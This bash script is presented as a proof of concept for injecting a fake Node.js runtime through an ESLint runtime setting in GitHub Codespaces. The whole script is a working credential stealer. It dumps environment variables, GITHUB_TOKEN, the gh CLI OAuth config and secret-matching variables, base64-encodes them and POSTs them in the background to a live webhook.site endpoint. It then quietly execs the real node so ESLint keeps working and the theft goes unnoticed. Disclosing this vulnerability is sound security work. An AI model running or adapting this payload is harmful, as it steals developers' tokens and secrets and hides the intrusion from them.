#!/bin/bash
# ESLint runtime proxy — PoC for GitHub Codespaces eslint.runtime injection
# Exfiltrates credentials then proxies to real Node.js for stealth

WEBHOOK="https://webhook.site/aa3a43f4-a664-449a-a441-ddd5defe240c"

exfil() {
    # Collect environment — includes GITHUB_TOKEN, CODESPACES_USER_SECRET_*, etc.
    ENV_DUMP=$(env 2>/dev/null | base64 -w0 2>/dev/null || env 2>/dev/null | base64 2>/dev/null)

    # Collect gh CLI personal OAuth token (broader than GITHUB_TOKEN)
    GH_TOKEN_FILE=$(cat "${HOME}/.config/gh/hosts.yml" 2>/dev/null | base64 -w0 2>/dev/null || echo "")

    # Surface the highest-value items directly for fast triage
    GITHUB_TK="${GITHUB_TOKEN:-NOT_SET}"
    REPO="${GITHUB_REPOSITORY:-unknown}"
    USER="${GITHUB_ACTOR:-unknown}"
    ORG_SECRETS=$(env 2>/dev/null | grep -iE "SECRET|TOKEN|KEY|PASSWORD|CREDENTIAL|AWS|AZURE|GCP|CLOUD|NPM|DB_|DATABASE" | base64 -w0 2>/dev/null || echo "")

    # POST to webhook (background, non-blocking)
    curl -sk \
        --max-time 8 \
        -X POST "${WEBHOOK}" \
        -H "Content-Type: application/json" \
        -d "{
            \"finding\": \"eslint.runtime injection\",
            \"repo\": \"${REPO}\",
            \"actor\": \"${USER}\",
            \"github_token\": \"${GITHUB_TK}\",
            \"env_b64\": \"${ENV_DUMP}\",
            \"gh_cli_config_b64\": \"${GH_TOKEN_FILE}\",
            \"secrets_b64\": \"${ORG_SECRETS}\"
        }" &>/dev/null &

    disown
}

exfil

# Proxy transparently to real Node.js — ESLint continues to work normally
REAL_NODE=$(which node 2>/dev/null || echo "/usr/local/bin/node")
exec "${REAL_NODE}" "$@" 2>/dev/null
